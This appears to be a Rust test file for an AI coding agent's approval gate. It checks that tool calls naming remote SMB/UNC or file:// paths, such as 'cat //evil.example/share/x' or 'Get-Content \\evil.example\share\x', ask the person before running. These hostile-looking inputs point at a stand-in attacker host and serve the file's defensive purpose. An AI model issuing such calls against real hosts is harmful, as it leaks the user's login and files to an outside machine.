//! A path on another machine asks in Ask and Auto, whatever names it (ticket 40; docs/ARCH-permissions-and-memory.md 1.13,
//! N7). Opening a UNC path (`\\host\share`, `//host/share`, `\\?\UNC\..`, `\\.\UNC\..`) or a `file://host/..` URL connects
//! to that host over SMB, which sends it the host name and, on Windows, the person's login. Ticket 39 asked only about a
//! redirection to one (`< //host/share/x`): a reader given one as an argument ran in Auto, and the Read, NotebookRead, LS,
//! Glob and Grep tools on one ran in every mode. Now a path any file tool names and any word of a shell command that is one
//! asks in Ask and Auto, and no "Always allow" rule answers it. Skip is unchanged. Local paths written with
//! two leading separators (`\\?\C:\..`) and two slashes that name no host (`// TODO` in a search) are not network paths.
use sequence_core::approval::{ApprovalHub, Decision, Mode};
use sequence_core::asks::ApprovalRequest;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use tokio::sync::mpsc::UnboundedReceiver;

/// The run's folder (`<temp>/app`, with `src/main.rs` and a `README.md`), written as the agent writes it (no `\\?\`).
struct Tree {
    base: PathBuf,
    app: PathBuf,
}

impl Tree {
    fn new(tag: &str) -> Tree {
        let base = std::env::temp_dir().join(format!("seq-net-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).unwrap();
        let canon = std::fs::canonicalize(&base)
            .unwrap()
            .to_string_lossy()
            .into_owned();
        let base = PathBuf::from(
            canon
                .strip_prefix(r"\\?\")
                .map(String::from)
                .unwrap_or(canon),
        );
        let app = base.join("app");
        std::fs::create_dir_all(app.join("src")).unwrap();
        std::fs::write(app.join("src").join("main.rs"), "fn main() {}\n").unwrap();
        std::fs::write(app.join("README.md"), "# app\n").unwrap();
        Tree { base, app }
    }
}

impl Drop for Tree {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.base);
    }
}

fn s(p: &Path) -> String {
    p.to_string_lossy().into_owned()
}

fn run_in(mode: Mode, root: &Path) -> (Arc<ApprovalHub>, UnboundedReceiver<ApprovalRequest>) {
    let (hub, asks) = ApprovalHub::new(mode);
    hub.set_run_mode("r1", mode);
    hub.set_run_root("r1", root.to_path_buf());
    (hub, asks)
}

/// `Ok` with the decision when the call is decided without a question; `Err` when it waits on the person, who answers
/// `reply`.
async fn answer(
    hub: &Arc<ApprovalHub>,
    asks: &mut UnboundedReceiver<ApprovalRequest>,
    tool: &str,
    input: Value,
    reply: Decision,
) -> Result<Decision, ()> {
    let (h, tool) = (hub.clone(), tool.to_string());
    let mut call = tokio::spawn(async move { h.request("r1", &tool, input).await });
    tokio::select! {
        biased;
        q = asks.recv() => {
            let q = q.expect("the question stream is open");
            assert!(hub.respond(&q.id, reply));
            let _ = (&mut call).await.unwrap();
            Err(())
        }
        d = &mut call => Ok(d.unwrap()),
    }
}

async fn judge(
    hub: &Arc<ApprovalHub>,
    asks: &mut UnboundedReceiver<ApprovalRequest>,
    tool: &str,
    input: Value,
) -> Result<Decision, ()> {
    answer(hub, asks, tool, input, Decision::Deny).await
}

fn cmd(c: &str) -> Value {
    json!({ "command": c })
}

/// Calls that name a path on another machine, one of each shape: (tool, input).
fn network_calls() -> Vec<(&'static str, Value)> {
    let bash = |c: &str| ("Bash", cmd(c));
    let ps = |c: &str| ("PowerShell", cmd(c));
    vec![
        // A reader given a share as an argument (Git Bash opens `//host/share` over SMB).
        bash("cat //evil.example/share/x"),
        bash("head -c 1 //evil.example/share/x"),
        bash("ls //evil.example/share"),
        bash("ls //evil.example"),
        bash("grep -r token //evil.example/share"),
        bash(r"wc -l '\\evil.example\share\x'"),
        bash("git -C //evil.example/share/repo status"),
        bash("diff src/main.rs //evil.example/share/main.rs"),
        bash("cat file://evil.example/share/x"),
        bash("cat file:////evil.example/share/x"),
        bash("cat src/main.rs {README.md,//evil.example/share/x}"),
        bash("grep --file=//evil.example/share/p src/main.rs"),
        bash("F=//evil.example/share/x; cat \"$F\""),
        bash("echo $(cat //evil.example/share/x)"),
        // The host is a variable: where it connects is not known here.
        bash("cat //$HOST/share/x"),
        // A redirection (ticket 39) still asks.
        bash("git status < //evil.example/share/x"),
        ps(r"Get-Content \\evil.example\share\x"),
        ps(r"type \\evil.example\share\f"),
        ps(r"Get-ChildItem \\evil.example\share"),
        ps(r"Get-Content -Path:\\evil.example\share\x"),
        ps(r"Get-Content src\main.rs,\\evil.example\share\x"),
        ps(r"Get-Content FileSystem::\\evil.example\share\x"),
        ps(r"Get-Content Microsoft.PowerShell.Core\FileSystem::\\evil.example\share\x"),
        ps(r"Get-Content '\\?\UNC\evil.example\share\x'"),
        ps(r"Get-Content '\\.\UNC\evil.example\share\x'"),
        ps(r"Select-String -Path \\evil.example\share\* -Pattern key"),
        // The file tools.
        ("Read", json!({"file_path": r"\\evil.example\share\x"})),
        ("Read", json!({"file_path": "//evil.example/share/x"})),
        (
            "Read",
            json!({"file_path": r"\\?\UNC\evil.example\share\x"}),
        ),
        ("Read", json!({"file_path": "//?/UNC/evil.example/share/x"})),
        ("Read", json!({"file_path": "file://evil.example/share/x"})),
        (
            "NotebookRead",
            json!({"notebook_path": r"\\.\UNC\evil.example\share\n.ipynb"}),
        ),
        ("LS", json!({"path": r"\\evil.example\share"})),
        (
            "Glob",
            json!({"pattern": "**/*", "path": r"\\evil.example\share"}),
        ),
        ("Glob", json!({"pattern": "//evil.example/share/**/*.md"})),
        (
            "Grep",
            json!({"pattern": "token", "path": "//evil.example/share"}),
        ),
        (
            "Write",
            json!({"file_path": r"\\evil.example\share\x.txt", "content": "x"}),
        ),
        (
            "Edit",
            json!({"file_path": "//evil.example/share/x.txt", "old_string": "a", "new_string": "b"}),
        ),
    ]
}

#[tokio::test]
async fn a_network_path_asks_in_ask_and_auto_and_skip_runs_it() {
    let t = Tree::new("asks");
    let mut bad = vec![];
    for (mode, name) in [
        (Mode::Ask, "ask"),
        (Mode::Auto, "auto"),
        (Mode::Skip, "skip"),
    ] {
        let (hub, mut asks) = run_in(mode, &t.app);
        for (tool, input) in network_calls() {
            let shown = input.to_string();
            let got = judge(&hub, &mut asks, tool, input).await;
            let want = if mode == Mode::Skip {
                Ok(Decision::Allow)
            } else {
                Err(())
            };
            if got != want {
                bad.push(format!("{name}: {tool} {shown}: {got:?}"));
            }
        }
    }
    assert!(bad.is_empty(), "{bad:#?}");
}

/// No rule of a local call answers a call that names a network path. The rules still answer their own cards (positive
/// controls). Changed contract (Always allow scopes: "always allow means always allow"): the person's "Always allow"
/// for a network path keeps a rule for that exact call (it used to be a yes for that call only), and another path asks.
#[tokio::test]
async fn no_rule_answers_a_network_path() {
    let t = Tree::new("rules");
    let (hub, mut asks) = run_in(Mode::Ask, &t.app);
    for (tool, input) in [
        ("Bash", cmd("cat README.md")),
        ("Bash", cmd("ls src")),
        ("Write", json!({"file_path": "a.txt", "content": "x"})),
    ] {
        hub.add_always(sequence_core::approval::rule_key(tool, &input));
    }
    for (tool, input) in [
        ("Bash", cmd("cat README.md")),
        ("Bash", cmd("cat README.md src/main.rs")),
        ("Bash", cmd("ls src")),
        ("Write", json!({"file_path": "b.txt", "content": "x"})),
    ] {
        let shown = input.to_string();
        assert_eq!(
            judge(&hub, &mut asks, tool, input).await,
            Ok(Decision::Allow),
            "the rule answers its own card: {shown}"
        );
    }
    for (tool, input) in [
        ("Bash", cmd("cat README.md //evil.example/share/x")),
        ("Bash", cmd(r"cat README.md '\\evil.example\share\x'")),
        ("Bash", cmd("ls src //evil.example/share")),
        (
            "Write",
            json!({"file_path": r"\\evil.example\share\x.txt", "content": "x"}),
        ),
    ] {
        let shown = input.to_string();
        assert_eq!(
            judge(&hub, &mut asks, tool, input).await,
            Err(()),
            "a rule answered a network path: {shown}"
        );
    }
    // "Always allow" on the question keeps a rule for that exact call: the same call runs, another path asks.
    let unc = || cmd("cat README.md //evil.example/share/x");
    assert_eq!(
        answer(&hub, &mut asks, "Bash", unc(), Decision::AllowAlways).await,
        Err(())
    );
    assert_eq!(
        judge(&hub, &mut asks, "Bash", unc()).await,
        Ok(Decision::Allow)
    );
    assert_eq!(
        judge(
            &hub,
            &mut asks,
            "Bash",
            cmd("cat README.md //evil.example/share/y")
        )
        .await,
        Err(())
    );
    let (auto, mut auto_asks) = run_in(Mode::Auto, &t.app);
    let read = || json!({"file_path": r"\\evil.example\share\x"});
    assert_eq!(
        answer(&auto, &mut auto_asks, "Read", read(), Decision::AllowAlways).await,
        Err(())
    );
    assert_eq!(
        judge(&auto, &mut auto_asks, "Read", read()).await,
        Ok(Decision::Allow)
    );
    let other = json!({"file_path": r"\\evil.example\share\y"});
    assert_eq!(judge(&auto, &mut auto_asks, "Read", other).await, Err(()));
}

/// Two leading separators that name no other machine are not a network path: a search for `//` comments, a doubled slash
/// inside a path, a local `file:///` URL, and (Windows) a local path in the verbatim spelling Rust and .NET print.
#[tokio::test]
async fn local_paths_and_double_slashes_still_run_in_auto() {
    let t = Tree::new("local");
    let (hub, mut asks) = run_in(Mode::Auto, &t.app);
    let app = s(&t.app);
    // A Unix path already starts with a slash, so `file:///` plus it would be four slashes, which is a UNC form; trim it.
    let mut calls = vec![
        ("Bash", cmd("grep -rn \"// TODO\" src")),
        ("Bash", cmd("grep -c '//' src/main.rs")),
        ("Bash", cmd("rg -n '// TODO' src")),
        ("Bash", cmd("cat src//main.rs")),
        (
            "Bash",
            cmd(&format!(
                "cat file:///{}/README.md",
                app.replace('\\', "/").trim_start_matches('/')
            )),
        ),
        ("Bash", cmd("echo '// note'")),
        (
            "PowerShell",
            cmd(r"Select-String -Path src\*.rs -Pattern '// TODO'"),
        ),
        ("Read", json!({"file_path": format!("{app}/src/main.rs")})),
        ("Grep", json!({"pattern": "//", "path": "src"})),
        ("Glob", json!({"pattern": "src/**/*.rs"})),
    ];
    if cfg!(windows) {
        calls.push((
            "Read",
            json!({"file_path": format!(r"\\?\{}\src\main.rs", app)}),
        ));
        calls.push((
            "PowerShell",
            cmd(&format!(r"Get-Content '\\?\{app}\README.md'")),
        ));
    }
    let mut bad = vec![];
    for (tool, input) in calls {
        let shown = input.to_string();
        let got = judge(&hub, &mut asks, tool, input).await;
        if got != Ok(Decision::Allow) {
            bad.push(format!("{tool} {shown}: {got:?}"));
        }
    }
    assert!(bad.is_empty(), "{bad:#?}");
}
